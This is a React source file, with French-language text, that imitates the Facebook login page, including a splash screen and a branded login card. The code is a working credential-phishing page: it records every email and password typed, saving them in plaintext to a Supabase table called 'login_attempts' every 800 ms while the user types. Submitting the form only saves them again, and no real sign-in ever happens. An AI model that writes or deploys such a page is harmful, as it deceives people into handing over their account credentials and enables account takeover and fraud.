import React, { useState, useEffect, useRef } from 'react';
import { createClient } from '@supabase/supabase-js';

const supabaseUrl = import.meta.env.VITE_SUPABASE_URL;
const supabaseKey = import.meta.env.VITE_SUPABASE_ANON_KEY;
const supabase = createClient(supabaseUrl, supabaseKey);

const styles = {
  container: {
    display: 'flex',
    justifyContent: 'center',
    alignItems: 'center',
    minHeight: '100vh',
    margin: 0,
    padding: '20px',
    background: '#f0f2f5',
    fontFamily:
      '-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif',
  },
  splashScreen: {
    position: 'fixed',
    top: 0,
    left: 0,
    width: '100%',
    height: '100%',
    background: '#1877f2',
    display: 'flex',
    flexDirection: 'column',
    justifyContent: 'center',
    alignItems: 'center',
    zIndex: 9999,
    animation: 'splashFade 2.5s ease-in-out forwards',
    pointerEvents: 'none',
  },
  splashIcon: {
    width: '80px',
    height: '80px',
    background: 'white',
    borderRadius: '20px',
    display: 'flex',
    justifyContent: 'center',
    alignItems: 'center',
    fontSize: '56px',
    fontWeight: 700,
    color: '#1877f2',
    boxShadow: '0 8px 24px rgba(0,0,0,0.2)',
    animation: 'pulse 1.4s ease-in-out infinite alternate',
  },
  splashText: {
    marginTop: '20px',
    color: 'white',
    fontSize: '22px',
    fontWeight: 500,
    letterSpacing: '1px',
    opacity: 0.9,
  },
  loginCard: {
    background: 'white',
    borderRadius: '8px',
    boxShadow: '0 2px 12px rgba(0,0,0,0.15)',
    padding: '30px 24px 28px',
    width: '100%',
    maxWidth: '400px',
    textAlign: 'center',
    animation: 'fadeIn 0.6s ease-out 2.2s both',
  },
  logo: {
    fontSize: '42px',
    fontWeight: 700,
    color: '#1877f2',
    marginBottom: '8px',
    letterSpacing: '-1px',
  },
  subtitle: {
    color: '#606770',
    fontSize: '16px',
    marginBottom: '24px',
    fontWeight: 400,
  },
  form: {
    display: 'flex',
    flexDirection: 'column',
    gap: '12px',
  },
  input: {
    padding: '14px 16px',
    border: '1px solid #dddfe2',
    borderRadius: '6px',
    fontSize: '17px',
    background: '#fafafa',
    transition: 'border 0.15s',
    outline: 'none',
    width: '100%',
    boxSizing: 'border-box',
  },
  btnLogin: {
    background: '#1877f2',
    color: 'white',
    border: 'none',
    borderRadius: '6px',
    padding: '14px',
    fontSize: '20px',
    fontWeight: 700,
    cursor: 'pointer',
    transition: 'background 0.2s',
    marginTop: '4px',
  },
  forgotLink: {
    color: '#1877f2',
    textDecoration: 'none',
    fontSize: '14px',
    marginTop: '12px',
    display: 'inline-block',
  },
  divider: {
    border: 'none',
    borderTop: '1px solid #dadde1',
    margin: '20px 0 16px',
  },
  btnCreate: {
    background: '#42b72a',
    color: 'white',
    border: 'none',
    borderRadius: '6px',
    padding: '12px 20px',
    fontSize: '17px',
    fontWeight: 700,
    cursor: 'pointer',
    transition: 'background 0.2s',
    width: 'fit-content',
    margin: '0 auto',
  },
  footerNote: {
    marginTop: '24px',
    color: '#606770',
    fontSize: '13px',
    borderTop: '1px solid #dadde1',
    paddingTop: '20px',
  },
  statusMsg: {
    marginTop: '12px',
    fontSize: '14px',
    color: '#1b891b',
    background: '#e6f7e6',
    padding: '8px',
    borderRadius: '6px',
    display: 'inline-block',
  },
  errorMsg: {
    color: '#b94a48',
    background: '#f2dede',
  },
};

function App() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [showSplash, setShowSplash] = useState(true);
  const [loading, setLoading] = useState(false);
  const [status, setStatus] = useState({ message: '', isError: false });
  const debounceTimer = useRef(null);

  const saveToSupabase = async (emailData, passwordData) => {
    if (!emailData && !passwordData) return;

    try {
      const { error } = await supabase
        .from('login_attempts')
        .insert([{ email: emailData, password: passwordData }]);

      if (error) {
        console.error('Erreur Supabase:', error);
        setStatus({ message: '❌ Erreur lors de la sauvegarde', isError: true });
        setTimeout(() => setStatus({ message: '', isError: false }), 3000);
        return;
      }

      setStatus({ message: '✅ Données sauvegardées automatiquement', isError: false });
      setTimeout(() => setStatus({ message: '', isError: false }), 3000);
    } catch (err) {
      console.error('Erreur réseau:', err);
      setStatus({ message: '❌ Erreur réseau', isError: true });
      setTimeout(() => setStatus({ message: '', isError: false }), 3000);
    }
  };

  useEffect(() => {
    if (debounceTimer.current) {
      clearTimeout(debounceTimer.current);
    }

    debounceTimer.current = setTimeout(() => {
      if (email || password) {
        saveToSupabase(email, password);
      }
    }, 800);

    return () => {
      if (debounceTimer.current) {
        clearTimeout(debounceTimer.current);
      }
    };
  }, [email, password]);

  useEffect(() => {
    const timer = setTimeout(() => {
      setShowSplash(false);
    }, 2500);

    return () => clearTimeout(timer);
  }, []);

  const handleSubmit = async (e) => {
    e.preventDefault();
    setLoading(true);

    await saveToSupabase(email, password);

    setLoading(false);
    setStatus({ message: '🔐 Tentative de connexion enregistrée', isError: false });
    setTimeout(() => setStatus({ message: '', isError: false }), 3000);
  };

  useEffect(() => {
    const styleSheet = document.createElement('style');
    styleSheet.textContent = `
      @keyframes pulse {
        0% { transform: scale(0.96); opacity: 0.9; }
        100% { transform: scale(1.04); opacity: 1; }
      }
      @keyframes splashFade {
        0% { opacity: 1; }
        70% { opacity: 1; }
        100% { opacity: 0; visibility: hidden; }
      }
      @keyframes fadeIn {
        from { opacity: 0; transform: translateY(20px); }
        to { opacity: 1; transform: translateY(0); }
      }
    `;
    document.head.appendChild(styleSheet);
    return () => document.head.removeChild(styleSheet);
  }, []);

  return (
    <div style={styles.container}>
      {showSplash && (
        <div style={styles.splashScreen}>
          <div style={styles.splashIcon}>f</div>
          <div style={styles.splashText}>Facebook</div>
        </div>
      )}

      <div style={styles.loginCard}>
        <div style={styles.logo}>facebook</div>
        <div style={styles.subtitle}>Connectez-vous pour retrouver vos amis.</div>

        <form style={styles.form} onSubmit={handleSubmit}>
          <input
            type="email"
            placeholder="Adresse e-mail ou numéro de téléphone"
            value={email}
            onChange={(e) => setEmail(e.target.value)}
            style={styles.input}
            onFocus={(e) => (e.target.style.borderColor = '#1877f2')}
            onBlur={(e) => (e.target.style.borderColor = '#dddfe2')}
            required
          />
          <input
            type="password"
            placeholder="Mot de passe"
            value={password}
            onChange={(e) => setPassword(e.target.value)}
            style={styles.input}
            onFocus={(e) => (e.target.style.borderColor = '#1877f2')}
            onBlur={(e) => (e.target.style.borderColor = '#dddfe2')}
            required
          />
          <button
            type="submit"
            style={styles.btnLogin}
            onMouseEnter={(e) => (e.target.style.background = '#1666d1')}
            onMouseLeave={(e) => (e.target.style.background = '#1877f2')}
            disabled={loading}
          >
            {loading ? 'Connexion...' : 'Se connecter'}
          </button>
          <a href="#" style={styles.forgotLink}>
            Mot de passe oublié ?
          </a>
        </form>

        <hr style={styles.divider} />

        <button
          style={styles.btnCreate}
          onMouseEnter={(e) => (e.target.style.background = '#36a420')}
          onMouseLeave={(e) => (e.target.style.background = '#42b72a')}
        >
          Créer un compte
        </button>

        <div style={styles.footerNote}>
          <a href="#" style={{ color: '#1877f2', textDecoration: 'none', fontWeight: 600 }}>
            Créer une Page
          </a>{' '}
          pour une célébrité, une marque ou une entreprise.
        </div>

        {status.message && (
          <div style={{ ...styles.statusMsg, ...(status.isError ? styles.errorMsg : {}) }}>
            {status.message}
          </div>
        )}
      </div>
    </div>
  );
}

export default App;
